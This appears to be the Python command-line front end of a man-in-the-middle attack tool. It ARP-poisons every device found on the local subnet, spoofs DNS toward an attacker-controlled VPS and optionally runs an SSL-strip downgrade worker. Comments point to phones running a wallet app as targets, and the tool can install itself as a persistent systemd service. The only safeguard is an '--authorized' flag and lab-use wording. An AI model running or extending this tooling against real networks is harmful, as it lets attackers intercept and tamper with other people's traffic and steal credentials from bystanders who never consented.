"""Command-line interface. One attack command, plus recovery/service.

    sudo attack --authorized               # detect network + discover + attack all
    sudo attack --authorized --preview     # read-only: show network/targets, exit
    sudo attack --authorized --fingerprint # optional nmap hints, then attack
    sudo attack restore                    # restore a crash journal
    sudo attack service install --authorized
    sudo attack service uninstall

`--preview` is the same detection/discovery path without any mutation or worker.
`--dry-run` runs the lifecycle with mutations and workers disabled.
"""

from __future__ import annotations

import argparse
import dataclasses
import json
import pathlib
import signal
import sys
import uuid

from .clock import SystemClock
from .config import (
    DEFAULT_DOMAIN,
    DEFAULT_STATE_DIR,
    DEFAULT_VPS_IP,
    DiscoveryConfig,
    PathsConfig,
    AttackConfig,
    build_settings,
    default_settings,
)
from .core import AttackController, AttackState, default_dependency_check
from .errors import ConfigError, AttackError
from .net import NetworkResolver, SystemDiscovery, SystemNetworkProbe, filter_devices
from .net.fingerprint import DEFAULT_PORTS, NmapFingerprinter
from .state import ChangeJournal, CleanupReport, LinuxHostStateAdapter, AttackLock
from .ui import Reporter

EXIT_OK = 0
EXIT_CONFIG = 2
EXIT_PREFLIGHT = 3
EXIT_UNRESOLVED = 4
EXIT_CLEANUP = 5

AUTHORIZATION_TEXT = (
    "Refusing to start: this attack ARP-poisons every device found on the local "
    "local subnet. Pass --authorized only on an isolated network you own or are "
    "explicitly authorized to test."
)


def _settings(
    args: argparse.Namespace,
    *,
    dry_run: bool | None = None,
    max_runtime: float | None = None,
) -> AttackConfig:
    base = default_settings()
    discovery = dataclasses.replace(
        base.discovery,
        max_targets=args.max_targets,
        scan_interval_s=args.scan_interval,
    )
    network = dataclasses.replace(
        base.network,
        interface=args.interface,
        expected_subnet=args.expected_subnet,
    )
    ssl_strip = bool(getattr(args, "ssl_strip", False))
    lab = dataclasses.replace(
        base.lab,
        domain=args.domain,
        vps_ip=args.vps_ip or "",
        enable_ssl_strip=ssl_strip,
        ssl_strip_upstream_port=(
            getattr(args, "ssl_strip_upstream_port", None)
            or base.lab.ssl_strip_upstream_port
        ),
    )
    workers = base.workers + ("ssl_strip",) if ssl_strip else base.workers
    limits = dataclasses.replace(
        base.limits,
        max_runtime_s=(
            getattr(args, "max_runtime", None) if max_runtime is None else max_runtime
        )
        or 0.0,
    )
    return build_settings(
        dry_run=base.dry_run if dry_run is None else dry_run,
        network=network,
        discovery=discovery,
        lab=lab,
        limits=limits,
        workers=workers,
        paths=PathsConfig(state_dir=args.state_dir),
    )


def _controller(
    settings: AttackConfig, clock: SystemClock, run_id: str
) -> AttackController:
    reporter = Reporter(clock, run_id, settings.limits.summary_interval_s)
    return AttackController(
        config=settings,
        clock=clock,
        network_probe=SystemNetworkProbe(),
        host=LinuxHostStateAdapter(),
        reporter=reporter,
        lock=AttackLock(settings.paths.lock_path),
        run_id=run_id,
        dependency_check=default_dependency_check,
        discovery=SystemDiscovery(clock, settings.discovery.max_scan_hosts),
    )


def _print_json(payload: object) -> None:
    print(json.dumps(payload, indent=2, sort_keys=True))


def _inspect(settings: AttackConfig, clock: SystemClock, fingerprint: bool) -> int:
    """Read-only network + discovery (+ optional nmap hints). No mutations."""
    resolution = NetworkResolver(SystemNetworkProbe(), settings.network).resolve()
    if not resolution.pinned or resolution.snapshot is None:
        _print_json(
            {
                "status": resolution.status.value,
                "reason": resolution.reason,
                "internet_interface": None,
            }
        )
        return EXIT_UNRESOLVED
    snapshot = resolution.snapshot
    result = SystemDiscovery(clock, settings.discovery.max_scan_hosts).scan(
        snapshot, settings.discovery.timeout_s
    )
    devices = filter_devices(list(result.devices), snapshot, settings.discovery)
    payload: dict[str, object] = {
        "internet_interface": snapshot.as_dict(),
        "discovery": {
            "source": result.source,
            "ok": result.ok,
            "error": result.error,
            "note": result.note,
        },
        "devices": [
            {"ip": device.ip, "mac": device.mac, "source": device.source}
            for device in devices
        ],
        "target_count": len(devices),
    }
    if fingerprint:
        fingerprints = NmapFingerprinter(
            clock, ports=DEFAULT_PORTS, timeout_s=120.0
        ).fingerprint(devices)
        payload["devices"] = [item.as_dict() for item in fingerprints]
        payload["note"] = (
            "nmap OS/vendor/port labels are heuristic hints, not proof a device "
            "is a phone or runs the wallet; target selection is unchanged"
        )
    _print_json(payload)
    return EXIT_OK if result.ok else EXIT_UNRESOLVED


def cmd_network(args: argparse.Namespace) -> int:
    settings = _settings(args)
    resolution = NetworkResolver(SystemNetworkProbe(), settings.network).resolve()
    _print_json(
        {
            "status": resolution.status.value,
            "reason": resolution.reason,
            "internet_interface": resolution.snapshot.as_dict()
            if resolution.snapshot
            else None,
            "candidates": [candidate.as_dict() for candidate in resolution.candidates],
        }
    )
    return EXIT_OK if resolution.pinned else EXIT_UNRESOLVED


def cmd_discover(args: argparse.Namespace) -> int:
    return _inspect(_settings(args), SystemClock(), False)


def cmd_fingerprint(args: argparse.Namespace) -> int:
    if not args.authorized:
        print(AUTHORIZATION_TEXT, file=sys.stderr)
        return EXIT_CONFIG
    return _inspect(_settings(args), SystemClock(), True)


def cmd_check(args: argparse.Namespace) -> int:
    clock = SystemClock()
    settings = _settings(args, dry_run=True)
    controller = _controller(settings, clock, args.run_id or "check")
    controller.start()
    controller.tick()
    usable = controller.state in (AttackState.RUNNING, AttackState.READY)
    _print_json(controller.status().as_dict() | {"dry_run": True})
    controller.request_stop("check complete")
    controller.tick()
    if usable and controller.cleanup_report and not controller.cleanup_report.unresolved:
        return EXIT_OK
    if usable:
        return EXIT_CLEANUP
    return EXIT_UNRESOLVED


def cmd_run(args: argparse.Namespace) -> int:
    preview = bool(args.preview)
    if not args.authorized and not preview:
        print(AUTHORIZATION_TEXT, file=sys.stderr)
        return EXIT_CONFIG
    clock = SystemClock()
    settings = _settings(
        args,
        dry_run=bool(args.dry_run or preview),
        max_runtime=args.max_runtime,
    )
    if preview:
        return _inspect(settings, clock, bool(args.fingerprint))
    if args.fingerprint:
        _inspect(settings, clock, True)
    run_id = args.run_id or uuid.uuid4().hex[:8]
    controller = _controller(settings, clock, run_id)

    def _stop(signum, _frame):
        controller.request_stop(f"signal {signum}")

    def _hup(_signum, _frame):
        controller.rearm()

    for sig in (signal.SIGINT, signal.SIGTERM):
        signal.signal(sig, _stop)
    if hasattr(signal, "SIGHUP"):
        signal.signal(signal.SIGHUP, _hup)
    return controller.run()


def cmd_restore(args: argparse.Namespace) -> int:
    clock = SystemClock()
    settings = _settings(args)
    journal_path = settings.paths.journal_path
    if not pathlib.Path(journal_path).exists():
        print(f"no recovery journal at {journal_path}; nothing to restore")
        return EXIT_OK
    try:
        journal = ChangeJournal.load(journal_path)
    except (OSError, json.JSONDecodeError, KeyError, ValueError) as exc:
        print(f"cannot load recovery journal {journal_path}: {exc}", file=sys.stderr)
        return EXIT_UNRESOLVED
    report = CleanupReport(
        run_id=journal.run_id,
        started_at=clock.now(),
        workers_stopped=True,
        notes=[
            "workers are assumed gone: restore ran in a separate process",
            "phone ARP restoration is not attempted without a live target scan",
        ],
    )
    journal.restore(LinuxHostStateAdapter(), report, clock.now())
    journal.save(journal_path)
    reporter = Reporter(clock, journal.run_id, settings.limits.summary_interval_s)
    reporter.cleanup(report, "Stopping")
    return EXIT_CLEANUP if report.unresolved else EXIT_OK


def _service_flags(args: argparse.Namespace) -> list[str]:
    flags = ["--state-dir", args.state_dir]
    if args.domain != DEFAULT_DOMAIN:
        flags += ["--domain", args.domain]
    if args.vps_ip:
        flags += ["--vps-ip", args.vps_ip]
    if args.interface:
        flags += ["--interface", args.interface]
    if args.expected_subnet:
        flags += ["--expected-subnet", args.expected_subnet]
    defaults = DiscoveryConfig()
    if args.max_targets != defaults.max_targets:
        flags += ["--max-targets", str(args.max_targets)]
    if args.scan_interval != defaults.scan_interval_s:
        flags += ["--scan-interval", str(args.scan_interval)]
    if getattr(args, "ssl_strip", False):
        flags += ["--ssl-strip"]
    if getattr(args, "ssl_strip_upstream_port", None):
        flags += ["--ssl-strip-upstream-port", str(args.ssl_strip_upstream_port)]
    return flags


def cmd_service(args: argparse.Namespace) -> int:
    from .service import install_service, uninstall_service

    if args.action == "install":
        if not args.authorized:
            print(AUTHORIZATION_TEXT, file=sys.stderr)
            return EXIT_CONFIG
        _settings(args)  # validate before installing
        return install_service(args.unit, args.python, _service_flags(args))
    return uninstall_service(args.unit)


def _add_common(p: argparse.ArgumentParser) -> None:
    defaults = default_settings()
    p.add_argument("--state-dir", default=DEFAULT_STATE_DIR)
    p.add_argument("--domain", default=DEFAULT_DOMAIN)
    p.add_argument(
        "--vps-ip",
        default=None,
        help="optional override; default is the auto-detected Kali interface IP",
    )
    p.add_argument(
        "--ssl-strip-upstream-port",
        type=int,
        default=None,
        help="attacker API HTTPS port upstream of the strip proxy (default 443)",
    )
    p.add_argument("--interface", default=None, help="optional interface pin")
    p.add_argument("--expected-subnet", default=None, help="optional subnet pin")
    p.add_argument("--max-targets", type=int, default=defaults.discovery.max_targets)
    p.add_argument(
        "--scan-interval", type=float, default=defaults.discovery.scan_interval_s
    )


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="attack",
        description="ARP/DNS attack program (authorized lab use only)",
    )
    sub = parser.add_subparsers(dest="command")

    run = sub.add_parser("run", help="detect, discover, and run the attack")
    _add_common(run)
    run.add_argument("--authorized", action="store_true")
    run.add_argument(
        "--preview",
        action="store_true",
        help="read-only: show network and discovered targets, then exit",
    )
    run.add_argument(
        "--fingerprint",
        action="store_true",
        help="optional nmap OS/port hints (does not change targets)",
    )
    run.add_argument(
        "--ssl-strip",
        action="store_true",
        help="also run the SSL-strip worker (HTTP->HTTPS downgrade; lab use)",
    )
    run.add_argument("--dry-run", action="store_true", help="zero mutations/workers")
    run.add_argument("--max-runtime", type=float, default=None, help="seconds")
    run.add_argument("--run-id", default=None)
    run.set_defaults(func=cmd_run)

    network = sub.add_parser("network", help="show internet-facing interface IP/MAC")
    _add_common(network)
    network.set_defaults(func=cmd_network)

    discover = sub.add_parser("discover", help="read-only scan of the local subnet")
    _add_common(discover)
    discover.set_defaults(func=cmd_discover)

    fingerprint = sub.add_parser(
        "fingerprint", help="optional nmap OS/port hints for discovered devices"
    )
    _add_common(fingerprint)
    fingerprint.add_argument("--authorized", action="store_true")
    fingerprint.add_argument("--ports", default=DEFAULT_PORTS)
    fingerprint.add_argument("--fingerprint-timeout", type=float, default=120.0)
    fingerprint.set_defaults(func=cmd_fingerprint)

    check = sub.add_parser("check", help="read-only lifecycle check")
    _add_common(check)
    check.add_argument("--run-id", default=None)
    check.set_defaults(func=cmd_check)

    restore = sub.add_parser("restore", help="restore from a saved change journal")
    _add_common(restore)
    restore.set_defaults(func=cmd_restore)

    service = sub.add_parser("service", help="install/remove the systemd unit")
    service.add_argument("action", choices=["install", "uninstall"])
    _add_common(service)
    service.add_argument("--unit", default="arp-attack")
    service.add_argument("--python", default=sys.executable)
    service.add_argument("--authorized", action="store_true")
    service.add_argument(
        "--ssl-strip",
        action="store_true",
        help="install the service with the SSL-strip worker enabled",
    )
    service.set_defaults(func=cmd_service)
    return parser


def main(argv: list[str] | None = None) -> int:
    raw = list(sys.argv[1:] if argv is None else argv)
    commands = {
        "run",
        "network",
        "discover",
        "fingerprint",
        "check",
        "restore",
        "service",
    }
    if not raw or (raw[0] not in commands and raw[0] not in ("-h", "--help")):
        raw = ["run", *raw]
    parser = build_parser()
    args = parser.parse_args(raw)
    try:
        return int(args.func(args))
    except ConfigError as exc:
        print(f"configuration error: {exc}", file=sys.stderr)
        return EXIT_CONFIG
    except AttackError as exc:
        print(f"attack run error: {exc}", file=sys.stderr)
        return EXIT_PREFLIGHT
